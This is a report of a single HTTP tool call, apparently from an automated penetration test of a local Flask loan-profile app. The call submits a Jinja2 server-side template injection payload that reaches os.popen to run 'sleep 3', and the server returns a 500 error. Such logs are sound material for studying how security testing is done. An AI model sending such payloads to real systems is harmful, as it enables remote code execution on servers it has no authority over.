# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-3
- **Call ID**: 3ELCsjT8RaJuLI9mZdMJYmP7fub

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ'
https: auto
method: POST
post-params: name={{config.__class__.__init__.__globals__['os'].popen('sleep 3').read()}}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32789/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32789/profile)
[info] request packet (524 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 205

name=%7B%7Bconfig.__class__.__init__.__globals__%5B%27os%27%5D.popen%28%27sleep+3%27%29.read%28%29%7D%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32789 is open
[info] dns: 242ns, connect: 176.159µs, server: 26.443936ms, total: 37.568781ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:524] saved to /home/djx/yakit-projects/temp/http-request-963072846.txt
[info] response packet [size:536] saved to /home/djx/yakit-projects/temp/http-response-1652627643.txt
[info] response packet (536 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 06:11:11 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
